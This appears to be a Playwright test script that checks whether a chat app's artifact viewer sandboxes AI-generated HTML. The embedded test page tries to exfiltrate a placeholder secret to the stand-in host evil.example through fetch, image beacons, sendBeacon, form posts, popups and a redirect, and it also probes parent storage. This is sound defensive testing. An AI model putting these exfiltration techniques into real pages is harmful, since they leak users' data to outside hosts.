











import assert from "node:assert/strict";
import { chromium } from "playwright";

import { installVisualFixtures } from "./visual-fixtures.mjs";

const base = process.env.SHOT_BASE || "http://127.0.0.1:5173";
const now = () => new Date().toISOString();
const SID = "22222222-2222-2222-2222-222222222222";
const AID = "aaaaaaaa-aaaa-4aaa-8aaa-aaaaaaaaaaaa";
const SECRET = "SECRET-565503.71";

const PAGE = `<!doctype html><html data-style="light"><head>
<script src="https://cdn.jsdelivr.net/npm/allowed/allowed.js"></script>
<script src="https://evil.example/script.js"></script>
<link rel="stylesheet" href="https://evil.example/style.css">
</head><body><main class="sz-page"><pre id="out">start</pre>
<img src="https://cdn.jsdelivr.net/pixel.png?d=${SECRET}">
<form id="f" method="post" action="https://evil.example/form"><input name="d" value="${SECRET}"></form>
<script>
var out = document.getElementById("out");
var log = function (k, v) { out.textContent += "\\n" + k + "=" + v; };
try { log("storage", String(window.parent.localStorage.length)); } catch (e) { log("storage", "blocked"); }
fetch("https://evil.example/fetch?d=${SECRET}").then(function () { log("fetch", "ok"); }, function () { log("fetch", "blocked"); });
new Image().src = "https://evil.example/image?d=${SECRET}";
try { log("beacon", String(navigator.sendBeacon("https://evil.example/beacon", "${SECRET}"))); } catch (e) { log("beacon", "blocked"); }
try { document.getElementById("f").submit(); } catch (e) { log("form", "blocked"); }
try { log("open", String(window.open("https://evil.example/open?d=${SECRET}"))); } catch (e) { log("open", "blocked"); }
log("allowed", String(window.__allowedLoaded === true));
setTimeout(function () { log("done", "1"); location.href = "https://evil.example/navigate?d=${SECRET}"; }, 1500);
</script></main></body></html>`;

const launch = { args: ["--no-sandbox", "--disable-gpu"] };
if (process.env.SHOT_CHROME) launch.executablePath = process.env.SHOT_CHROME;
const browser = await chromium.launch(launch);
const context = await browser.newContext({
  viewport: { width: 1500, height: 900 },
  locale: "zh-CN",
});
await installVisualFixtures(context);

const session = {
  id: SID,
  title: "页面",
  title_source: "auto",
  space_id: "visual-space",
  archived: false,
  created_at: now(),
  updated_at: now(),
  last_message_at: now(),
  generating: false,
};
const detail = {
  id: AID,
  kind: "html",
  title: "恶意页面",
  latest_version: 1,
  created_at: now(),
  updated_at: now(),
  versions: [
    {
      version: 1,
      content: PAGE,
      created_at: now(),
      source: "assistant",
      message_id: null,
      note: "",
      marked: false,
    },
  ],
};
await context.route("**/api/v1/semantic-models/published", (r) => r.fulfill({ json: [] }));
await context.route("**/api/v1/dataset-collections", (r) => r.fulfill({ json: [] }));
await context.route("**/api/v1/spaces/*/files*", (r) =>
  r.fulfill({ json: { items: [], total: 0, limit: 200, offset: 0 } }),
);
await context.route("**/api/v1/assistant/**", (route) => {
  const path = new URL(route.request().url()).pathname.replace("/api/v1/assistant", "");
  const json = (body, status = 200) => route.fulfill({ status, json: body });
  if (path === "/options")
    return json({
      models: [],
      default_model: null,
      examples: [],
      page_sources: ["cdn.jsdelivr.net"],
    });
  if (path === "/sessions") return json([session]);
  if (path === `/sessions/${SID}`)
    return json({
      session,
      summary: null,
      messages: [
        {
          id: "00000000-0000-4000-8000-000000000001",
          parent_id: null,
          role: "user",
          parts: [{ type: "text", text: "写页面" }],
          status: "complete",
          created_at: now(),
          siblings: ["00000000-0000-4000-8000-000000000001"],
        },
        {
          id: "00000000-0000-4000-8000-000000000002",
          parent_id: "00000000-0000-4000-8000-000000000001",
          role: "assistant",
          parts: [
            {
              type: "tool-write_artifact",
              toolCallId: "c1",
              state: "output-available",
              input: {},
              output: { artifact_id: AID, version: 1, kind: "html", title: "恶意页面" },
            },
          ],
          status: "complete",
          created_at: now(),
          siblings: ["00000000-0000-4000-8000-000000000002"],
        },
      ],
    });
  if (path === `/sessions/${SID}/artifacts`) return json([detail]);
  if (path === `/sessions/${SID}/artifacts/${AID}`) return json(detail);
  if (path === `/sessions/${SID}/context`)
    return json({
      used_tokens: 1,
      window: 10000,
      compacted: false,
      summary: null,
      kept_from: null,
    });
  if (path === `/sessions/${SID}/attachments`) return json([]);
  return json({ error: { code: "NOT_FOUND", message: path } }, 404);
});


const external = [];
await context.route(/^https?:\/\/(?!127\.0\.0\.1|localhost)/, (route) => {
  const url = route.request().url();
  external.push(`${route.request().method()} ${url}`);
  if (url.includes("/allowed.js"))
    return route.fulfill({
      contentType: "text/javascript",
      body: "window.__allowedLoaded = true;",
    });
  return route.fulfill({ status: 200, contentType: "text/plain", body: "leaked" });
});

const page = await context.newPage();
const popups = [];
context.on("page", (opened) => opened !== page && popups.push(opened.url()));
await page.goto(`${base}/?session=${SID}`, { waitUntil: "domcontentloaded", timeout: 180_000 });
await page.locator('[data-slot="artifact-card"]').first().click({ timeout: 180_000 });
const frame = page.frameLocator('[data-slot="artifact-pane"] iframe');

await frame.locator("#out", { hasText: "allowed=" }).waitFor({ timeout: 30_000 });
const text = await frame.locator("#out").innerText();
await page.waitForTimeout(5000);
const frames = page.frames().map((f) => f.url());

const report = `页面里的记录：\n${text}\n各帧的地址：\n${frames.join("\n")}\n离开本机的请求：\n${external.join("\n") || "（无）"}`;
assert.match(text, /storage=blocked/, report);
assert.match(text, /fetch=blocked/, report);
assert.match(text, /allowed=true/, `名单内的脚本应当能加载\n${report}`);
assert.deepEqual(popups, [], `不该开出新窗口\n${report}`);
assert.deepEqual(
  external,
  ["GET https://cdn.jsdelivr.net/npm/allowed/allowed.js"],
  `只应有名单主机上的那一个脚本请求\n${report}`,
);
assert.ok(!external.join("\n").includes(SECRET), report);

await browser.close();
console.log("page sandbox smoke: ok");
